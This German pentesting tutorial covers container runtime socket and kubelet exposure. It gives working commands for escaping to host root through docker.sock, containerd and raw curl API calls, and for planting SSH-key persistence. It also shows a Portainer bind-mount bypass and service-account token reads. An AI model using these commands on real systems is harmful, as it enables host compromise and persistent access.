# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Runtime-API- und Daemon-Exposition

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Viele tatsächliche Container-Kompromittierungen beginnen überhaupt nicht mit einer Namespace-Escape. Sie beginnen mit dem Zugriff auf die Runtime-Steuerungsebene. Wenn ein Workload über einen eingebundenen Unix-Socket oder einen exponierten TCP-Listener mit `dockerd`, `containerd`, CRI-O, Podman oder kubelet kommunizieren kann, kann der Angreifer möglicherweise einen neuen Container mit erweiterten Berechtigungen anfordern, das Host-Dateisystem einbinden, Host-Namespaces beitreten oder sensible Knoteninformationen abrufen. In solchen Fällen ist die Runtime-API die eigentliche Sicherheitsgrenze, und ihre Kompromittierung kommt praktisch einer Kompromittierung des Hosts gleich.

Deshalb sollte die Offenlegung von Runtime-Sockets getrennt von Kernel-Schutzmaßnahmen dokumentiert werden. Ein Container mit gewöhnlichem seccomp, Capabilities und MAC-Einschränkungen kann dennoch nur einen API-Aufruf von einer Kompromittierung des Hosts entfernt sein, wenn `/var/run/docker.sock` oder `/run/containerd/containerd.sock` in ihn eingebunden ist. Die Kernel-Isolierung des aktuellen Containers kann genau wie vorgesehen funktionieren, während die Runtime-Verwaltungsebene weiterhin vollständig offengelegt ist.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Daemon-Zugriffsmodelle

Docker Engine stellt seine privilegierte API traditionell über den lokalen Unix-Socket unter `unix:///var/run/docker.sock` bereit. Historisch wurde sie auch über TCP-Listener wie `tcp://0.0.0.0:2375` oder einen TLS-geschützten Listener auf `2376` aus der Ferne zugänglich gemacht. Wird der Daemon ohne starkes TLS und Client-Authentifizierung aus der Ferne exponiert, wird die Docker-API faktisch zu einer Remote-Root-Schnittstelle.

containerd, CRI-O, Podman und kubelet weisen ähnliche Angriffsflächen mit weitreichenden Auswirkungen auf. Die Namen und Arbeitsabläufe unterscheiden sich, die Logik jedoch nicht. Wenn die Schnittstelle es dem Aufrufer ermöglicht, Workloads zu erstellen, Host-Pfade einzubinden, Anmeldedaten abzurufen oder laufende Container zu verändern, handelt es sich um einen privilegierten Verwaltungskanal, der entsprechend behandelt werden sollte.

Eine Weboberfläche zur Containerverwaltung kann dieselbe Grenze offenlegen, ohne dem lokalen Konto direkten Socket-Zugriff zu gewähren. Zum Beispiel dokumentierte [Portainer-Issue #493](https://github.com/portainer/portainer/issues/493) das Zurücksetzen eines Administratorpassworts ohne Authentifizierung in einem älteren Build der Version 1.11.1. Betrachten Sie eine lokal erreichbare Benutzeroberfläche lediglich als Ansatzpunkt für eine Prüfung: Überprüfen Sie den installierten Build und das Authentifizierungsverhalten, die tatsächlichen Administratorrechte und ob der verwaltete Endpunkt Container mit einem beschreibbaren Host-Bind-Mount erstellen kann. [Portainer dokumentiert](https://docs.portainer.io/admin/environments/add/docker/socket), dass eine socketgestützte Verwaltung Zugriff auf den Docker-Socket erfordert; ein rootless oder eingeschränkter Endpunkt verändert die Auswirkungen auf den Host. Leiten Sie den Authentifizierungsfehler oder Root-Zugriff auf den Host nicht allein aus einem Prozessnamen, einem Port oder einer Versionszeichenfolge ab.

Folgende gängige lokale Pfade sollten überprüft werden:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Ältere oder stärker spezialisierte Stacks stellen möglicherweise auch Endpunkte wie `dockershim.sock`, `frakti.sock` oder `rktlet.sock` bereit. Diese sind in modernen Umgebungen weniger verbreitet, sollten aber bei ihrem Auftreten mit derselben Vorsicht behandelt werden, da sie Runtime-Steuerungsschnittstellen und keine gewöhnlichen Anwendungssockets darstellen.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Entsprechende Docker-API-Mount-Varianten am Verwaltungsproxy überprüfen

Eine Verwaltungsoberfläche kann das Erstellen von Containern erlauben und gleichzeitig Host-Bind-Mounts verbieten. Sowohl Zeichenfolgen in `HostConfig.Binds` als auch Objekte in `HostConfig.Mounts` können über die Docker-API Bind-Mounts anfordern. Ein Proxy von Portainer zum Erstellen von Containern prüfte `Binds`, übersah jedoch Einträge in `Mounts` mit `Type: "bind"`. Ein authentifizierter Benutzer ohne Administratorrechte, der Container erstellen durfte, konnte trotz der Einschränkung für Bind-Mounts das alternative Feld verwenden.<sup>[[3]](#references)[[4]](#references)</sup> Der relevante Ausschnitt aus dem Request-Body lautet:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Akzeptiert der betroffene Proxy die Anfrage, bindet der Daemon die Quelle mit seinen eigenen Berechtigungen ein; ein Lese-/Schreib-Mount kann Container Zugriff auf Host-Dateien gewähren. Dies ist eine Autorisierungslücke im Proxy und kein unauthentifizierter Zugriff auf den Docker-Daemon. Prüfen Sie beim Bewerten der Einschränkung für Bind-Mounts im Proxy beide API-Formen.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Sicherer Fernzugriff

Muss ein Daemon über den lokalen Socket hinaus erreichbar sein, sollte die Verbindung mit TLS geschützt werden, vorzugsweise mit gegenseitiger Authentifizierung, sodass der Daemon den Client und der Client den Daemon überprüft. Die alte Gewohnheit, den Docker-Daemon der Einfachheit halber über unverschlüsseltes HTTP zu öffnen, ist einer der gefährlichsten Fehler bei der Containerverwaltung, da die API leistungsfähig genug ist, um direkt privilegierte Container zu erstellen.

Das historische Docker-Konfigurationsmuster sah folgendermaßen aus:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

Auf Hosts mit systemd kann die Daemon-Kommunikation auch als `fd://` erscheinen. Das bedeutet, dass der Prozess einen von systemd vorab geöffneten Socket übernimmt, statt selbst direkt an ihn zu binden. Die wichtige Erkenntnis betrifft nicht die genaue Syntax, sondern die Sicherheitsfolgen. Sobald der Daemon über einen nicht streng berechtigten lokalen Socket hinaus Verbindungen annimmt, sind Transportsicherheit und Client-Authentifizierung zwingend erforderlich und keine bloßen zusätzlichen Schutzmaßnahmen mehr.

## <span class="translation-source-anchor" id="abuse"></span>Missbrauch

Wenn ein Runtime-Socket vorhanden ist, prüfen Sie, um welchen es sich handelt, ob ein kompatibler Client verfügbar ist und ob HTTP- oder gRPC-Zugriff möglich ist:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Diese Befehle sind nützlich, weil sie zwischen einem nicht vorhandenen Pfad, einem eingebundenen, aber unzugänglichen Socket und einer aktiven privilegierten API unterscheiden. Wenn der Client funktioniert, stellt sich als Nächstes die Frage, ob die API einen neuen Container mit einem Host-Bind-Mount oder gemeinsam genutzten Host-Namespaces starten kann.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>Wenn kein Client installiert ist

Dass `docker`, `podman` oder eine andere benutzerfreundliche CLI fehlt, bedeutet nicht, dass der Socket sicher ist. Die Docker Engine kommuniziert über HTTP über ihren Unix-Socket, und Podman stellt über `podman system service` sowohl eine Docker-kompatible API als auch eine native Libpod-API bereit. Das bedeutet, dass eine minimale Umgebung mit nur `curl` möglicherweise bereits ausreicht, um den Daemon zu steuern:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

Bei der PHP-Codeausführung mit Einschränkung durch `open_basedir` bleiben [Unix-Socket-Verbindungen ein separater Zugriffsweg](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir), sofern der PHP-Prozess über die nötigen Betriebssystemberechtigungen zum Verbinden verfügt.

Das ist bei der Nachausnutzung relevant, da Verteidiger manchmal die üblichen Client-Binärdateien entfernen, den Management-Socket aber eingebunden lassen. Beachten Sie bei Podman-Hosts, dass sich der besonders wichtige Pfad bei Rootful- und Rootless-Bereitstellungen unterscheidet: `unix:///run/podman/podman.sock` bei Rootful-Dienstinstanzen und `unix://$XDG_RUNTIME_DIR/podman/podman.sock` bei Rootless-Instanzen.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Vollständiges Beispiel: Vom Docker-Socket zu Root-Rechten auf dem Host

Wenn `docker.sock` erreichbar ist, besteht der klassische Ausbruch darin, einen neuen Container zu starten, der das Root-Dateisystem des Hosts einbindet, und dann mit `chroot` dorthin zu wechseln:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Dadurch wird eine direkte Ausführung mit Root-Rechten auf dem Host über den Docker-Daemon ermöglicht. Die Auswirkungen beschränken sich nicht auf das Lesen von Dateien. Im neuen Container kann der Angreifer Hostdateien verändern, Zugangsdaten abgreifen, Persistenz einrichten oder weitere privilegierte Workloads starten.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Vollständiges Beispiel: Vom Docker-Socket zu den Namespaces des Hosts

Wenn der Angreifer statt des reinen Dateisystemzugriffs lieber in die Namespaces des Hosts wechseln möchte:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Bei diesem Vorgehen wird der Host erreicht, indem die Laufzeitumgebung angewiesen wird, einen neuen Container mit explizitem Zugriff auf die Host-Namespaces zu erstellen, statt den vorhandenen Container auszunutzen.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Persistenzmuster über den Docker-Socket

Die Laufzeitsteuerung kann auch zur Einrichtung von Persistenz statt für eine einmalige Shell verwendet werden. Das allgemeine Muster besteht darin, einen Hilfscontainer mit einem Host-Mount zu erstellen, autorisierte Zugangsdaten oder einen Start-Hook in das eingebundene Host-Dateisystem zu schreiben und anschließend zu überprüfen, ob der Host diese übernimmt.

Beispielaufbau:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Je nachdem, was der Operator nachweisen möchte, kann dasselbe Prinzip auf systemd-Units, Cron-Dateien, Anwendungsstartdateien oder SSH-Schlüssel angewendet werden. Entscheidend ist, dass die persistente Änderung über die Berechtigungen des Laufzeit-Daemons auf das Host-Dateisystem erfolgt und nicht durch zusätzliche Rechte im ursprünglichen Container.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Pivot über die rohe Docker-API mit einem Hilfscontainer

Wenn die Docker-CLI fehlt, lässt sich derselbe Ablauf mit einem Hilfscontainer und Host-Mount über HTTP über den Unix-Socket ausführen. Der allgemeine Ablauf lautet: API prüfen, einen Hilfscontainer mit einem Host-Bind-Mount erstellen, ihn starten, eine Exec-Instanz erstellen und diese Exec-Instanz starten.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Die letzte `/exec/<id>/start`-Anfrage hängt von der zurückgegebenen Exec-ID ab. Der sicherheitsrelevante Punkt ist jedoch unabhängig von der genauen JSON-Verarbeitung: Der rohe API-Zugriff auf einen Docker-Daemon mit Root-Rechten genügt, um einen leistungsfähigeren Hilfs-Workload anzufordern.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Vollständiges Beispiel: containerd-Socket

Ein eingebundener `containerd`-Socket ist normalerweise genauso gefährlich:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Wenn ein Client verfügbar ist, der Docker ähnlicher ist, kann `nerdctl` praktischer sein als `ctr`, da es vertraute Flags wie `--privileged`, `--pid=host` und `-v` unterstützt:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Auch hier besteht die Auswirkung in einer Kompromittierung des Hosts. Selbst wenn Docker-spezifische Werkzeuge fehlen, kann eine andere Laufzeit-API dieselben administrativen Möglichkeiten bieten. Auf Kubernetes-Knoten kann auch `crictl` für die Aufklärung und die Interaktion mit Containern genügen, da es direkt mit dem CRI-Endpunkt kommuniziert.

### BuildKit-Socket

`buildkitd` wird leicht übersehen, weil viele es für „nur das Build-Backend“ halten, aber der Daemon ist dennoch eine privilegierte Steuerungsebene. Ein erreichbarer `buildkitd.sock` kann einem Angreifer ermöglichen, beliebige Build-Schritte auszuführen, die Fähigkeiten des Workers zu untersuchen und lokale Kontexte aus der kompromittierten Umgebung zu verwenden, sowie gefährliche Berechtigungen wie `network.host` oder `security.insecure` anzufordern, sofern der Daemon entsprechend konfiguriert wurde.

Nützliche erste Interaktionen sind:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Wenn der Daemon Build-Anfragen akzeptiert, sollte geprüft werden, ob unsichere Berechtigungen verfügbar sind:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Die genauen Auswirkungen hängen von der Daemon-Konfiguration ab, aber ein BuildKit-Dienst mit Root-Rechten und großzügig vergebenen Berechtigungen ist keine harmlose Entwicklerhilfe. Behandeln Sie ihn als weitere hoch relevante administrative Angriffsfläche, insbesondere auf CI-Runnern und gemeinsam genutzten Build-Knoten.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>Kubelet-API über TCP

Der Kubelet ist keine Container-Runtime, gehört aber weiterhin zur Knotenverwaltungsebene und fällt häufig in dieselbe Diskussion über Vertrauensgrenzen. Wenn der sichere Port des Kubelets `10250` vom Workload aus erreichbar ist oder Knotenzugangsdaten, Kubeconfigs oder Proxyberechtigungen offengelegt werden, kann der Angreifer möglicherweise Pods auflisten, Protokolle abrufen, oder Befehle in knotennahen Containern ausführen, ohne jemals den Admission-Pfad des Kubernetes-API-Servers zu berühren.

Beginnen Sie mit einer einfachen Erkundung:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Wenn der Kubelet- oder API-Server-Proxy-Pfad `exec` autorisiert, kann ein WebSocket-fähiger Client dies in Codeausführung in anderen Containern auf dem Knoten umwandeln. Deshalb ist `nodes/proxy` mit nur `get`-Berechtigung gefährlicher, als es klingt: Die Anfrage kann weiterhin Kubelet-Endpunkte erreichen, die Befehle ausführen, und diese direkten Interaktionen mit dem Kubelet erscheinen nicht in den üblichen Kubernetes-Auditprotokollen.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Prüfungen

Ziel dieser Prüfungen ist festzustellen, ob der Container eine Verwaltungsebene erreichen kann, die außerhalb der Vertrauensgrenze hätte bleiben sollen.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Das ist hier interessant:

- Ein eingebundener Runtime-Socket ist in der Regel ein direktes Administrationsmittel und nicht bloß eine Offenlegung von Informationen.
- Ein TCP-Listener auf `2375` ohne TLS sollte als Bedingung für eine Kompromittierung aus der Ferne behandelt werden.
- Umgebungsvariablen wie `DOCKER_HOST` weisen oft darauf hin, dass der Workload absichtlich für die Kommunikation mit der Host-Runtime ausgelegt wurde.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Standardwerte der Laufzeitumgebung

| Laufzeitumgebung / Plattform | Standardzustand | Standardverhalten | Häufige manuelle Abschwächungen |
| --- | --- | --- | --- |
| Docker Engine | Standardmäßig lokaler Unix-Socket | `dockerd` lauscht auf dem lokalen Socket, und der Daemon läuft üblicherweise mit Root-Rechten | Einbinden von `/var/run/docker.sock`, Offenlegen von `tcp://...:2375`, schwaches oder fehlendes TLS auf `2376` |
| Podman | CLI standardmäßig ohne Daemon | Für die gewöhnliche lokale Nutzung ist kein dauerhaft laufender privilegierter Daemon erforderlich; API-Sockets können dennoch verfügbar gemacht werden, wenn `podman system service` aktiviert ist | `podman.sock` verfügbar machen, den Dienst umfassend ausführen, Root-API verwenden |
| containerd | Lokaler privilegierter Socket | Administrative API, die über den lokalen Socket bereitgestellt und üblicherweise von übergeordneten Tools verwendet wird | `containerd.sock` einhängen, umfassenden Zugriff auf `ctr` oder `nerdctl` gewähren, privilegierte Namespaces verfügbar machen |
| CRI-O | Lokaler privilegierter Socket | Der CRI-Endpunkt ist für vertrauenswürdige node-lokale Komponenten vorgesehen | `crio.sock` einhängen, den CRI-Endpunkt nicht vertrauenswürdigen Workloads verfügbar machen |
| Kubernetes-Kubelet | Node-lokale Verwaltungs-API | Das Kubelet sollte nicht allgemein von Pods erreichbar sein; je nach Authentifizierung und Autorisierung kann der Zugriff Pod-Status, Anmeldedaten und Ausführungsfunktionen offenlegen | Kubelet-Sockets oder -Zertifikate einhängen, schwache Kubelet-Authentifizierung, Host-Netzwerk mit erreichbarem Kubelet-Endpunkt |



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Ausnutzung des containerd-Sockets, Teil 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Risiken durch Umgehung des Kubernetes-API-Servers](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainer-Sicherheitshinweis – Umgehung der Bind-Mount-Beschränkung über HostConfig.Mounts](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist – Virtualisierungssicherheit: Ransomware-Fälle bei ESXi und Proxmox](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
